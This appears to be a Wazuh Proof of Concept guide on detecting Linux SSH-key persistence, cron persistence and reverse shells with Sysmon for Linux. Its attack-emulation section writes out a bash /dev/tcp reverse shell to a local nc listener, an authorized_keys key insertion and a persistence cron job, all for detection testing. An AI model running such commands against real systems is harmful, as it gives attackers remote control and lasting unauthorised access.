.. Copyright (C) 2015, Wazuh, Inc.

.. meta::
   :description: Learn how to detect SSH key persistence, cron persistence, and a reverse shell on Linux endpoints with Wazuh and Sysmon for Linux in the Proof of Concept guide.

Detecting Linux persistence and reverse shells
==============================================

After they get into a Linux endpoint, threat actors add an SSH key or a cron job so they can come back. They also open a reverse shell to control the endpoint remotely. `Sysmon for Linux <https://github.com/microsoft/Sysmon-Linux>`__ records process starts and file writes in the system log. The Wazuh agent reads the system log by default, and the standard ``linux`` integration decodes the Sysmon for Linux events and generates the findings.

In this use case, you install Sysmon for Linux on the Ubuntu endpoint, add SSH key and cron persistence, and open a reverse shell.

Endpoints
---------

This use case needs one monitored Ubuntu endpoint with the Wazuh agent installed.

+--------------+-------------------------------------------------------------------------------------------------+
| Endpoint     | Role                                                                                            |
+==============+=================================================================================================+
| Ubuntu 24.04 | You install Sysmon for Linux, add the persistence, and open the reverse shell on this endpoint. |
+--------------+-------------------------------------------------------------------------------------------------+

Configuration
-------------

Install and configure Sysmon for Linux on the Ubuntu endpoint. You don't change the Wazuh agent configuration.

#. Add the Microsoft package repository and install Sysmon for Linux:

   .. code-block:: console

      $ wget -q https://packages.microsoft.com/config/ubuntu/$(lsb_release -rs)/packages-microsoft-prod.deb
      $ sudo dpkg -i packages-microsoft-prod.deb
      $ sudo apt update
      $ sudo apt install -y sysmonforlinux

#. Create the ``/opt/sysmon`` directory:

   .. code-block:: console

      $ sudo mkdir -p /opt/sysmon

#. Create the ``/opt/sysmon/config.xml`` file with the following content. It logs every process start and the file writes in ``.ssh`` folders and cron folders:

   .. code-block:: xml

      <Sysmon schemaversion="4.81">
        <EventFiltering>
          <RuleGroup name="" groupRelation="or">
            <ProcessCreate onmatch="exclude" />
          </RuleGroup>
          <RuleGroup name="" groupRelation="or">
            <FileCreate onmatch="include">
              <TargetFilename condition="contains">/.ssh/</TargetFilename>
              <TargetFilename condition="begin with">/etc/cron</TargetFilename>
              <TargetFilename condition="begin with">/var/spool/cron</TargetFilename>
            </FileCreate>
          </RuleGroup>
        </EventFiltering>
      </Sysmon>

#. Install the Sysmon service with the configuration file:

   .. code-block:: console

      $ sudo sysmon -accepteula -i /opt/sysmon/config.xml

#. Check that the service is running:

   .. code-block:: console

      $ systemctl is-active sysmon

   The output is ``active``.

Verify data ingestion
---------------------

When you install the configuration, Sysmon logs a configuration change event.

#. In the Wazuh dashboard, go to **Threat intelligence** > **Threat Hunting** and click the **Findings** tab.

#. Enter ``event.dataset: sysmon`` in the search bar and click **Update**. You see the ``Configuration modified`` finding for the Ubuntu endpoint.

Attack emulation
----------------

Run these steps on the Ubuntu endpoint as a regular user.

#. Create an SSH key pair and add the public key to your ``authorized_keys`` file, the way a threat actor adds a key for later access:

   .. code-block:: console

      $ ssh-keygen -q -t ed25519 -N "" -C poc-key -f /tmp/poc-key
      $ mkdir -p ~/.ssh
      $ cat /tmp/poc-key.pub | tee -a ~/.ssh/authorized_keys

#. Add a cron job that runs a script every 5 minutes:

   .. code-block:: console

      $ (crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/update.sh") | crontab -
      $ crontab -l

   The output shows the ``*/5 * * * * /tmp/update.sh`` line.

#. Start a listener in the background to receive the reverse shell:

   .. code-block:: console

      $ timeout 30 nc -lnvp 4444 &

#. Open a reverse shell to the listener:

   .. code-block:: console

      $ timeout 5 bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1'

The shell connects to the listener and closes after 5 seconds.

View the findings
-----------------

You see ``SSH authorized_keys modified``, ``Linux cron/at persistence created``, and ``Linux reverse shell execution`` findings a few minutes after the commands.

#. In the Wazuh dashboard, go to **Threat intelligence** > **Threat Hunting** and click the **Findings** tab.

#. Enter ``event.dataset: sysmon`` in the search bar and click **Update**.

   .. thumbnail:: /images/poc/linux-persistence-findings.png
      :title: Persistence and reverse shell findings
      :alt: Findings tab listing the Linux reverse shell, cron persistence, and SSH authorized_keys findings for the Ubuntu endpoint
      :align: center
      :width: 80%

Expand a finding and check ``process.command_line`` to see the command that created the persistence or the shell. The ``crontab -`` command also generates ``Sudo command targeting a persistence path - crontab -``.

Troubleshooting
---------------

Run these checks when the expected findings don't appear.

+--------------------------------------+------------------------------------------------------------------------------------------------------------------------+
| Check                                | How                                                                                                                    |
+======================================+========================================================================================================================+
| Sysmon logs events                   | The ``sudo journalctl -t sysmon -n 5 --no-pager`` command prints recent Sysmon events.                                 |
+--------------------------------------+------------------------------------------------------------------------------------------------------------------------+
| Events reach Wazuh                   | In **Explore** > **Discover**, select the ``wazuh-events-v5*`` index pattern and search for ``event.dataset: sysmon``. |
+--------------------------------------+------------------------------------------------------------------------------------------------------------------------+
| The ``linux`` integration is enabled | **Ruleset management** > **Overview** shows ``linux`` enabled.                                                         |
+--------------------------------------+------------------------------------------------------------------------------------------------------------------------+

Clean up
--------

Restore your lab snapshot, or complete these steps on the Ubuntu endpoint.

#. Uninstall Sysmon for Linux first, so that removing the persistence doesn't generate new findings:

   .. code-block:: console

      $ sudo sysmon -u
      $ sudo apt remove -y sysmonforlinux
      $ sudo apt autoremove -y

   The ``sysmon -u`` output includes ``Sysmon stopped.``

#. Remove the cron job, the SSH key, and the key files:

   .. code-block:: console

      $ crontab -l | grep -v "/tmp/update.sh" | crontab -
      $ sed -i '/poc-key/d' ~/.ssh/authorized_keys
      $ rm -f /tmp/poc-key /tmp/poc-key.pub
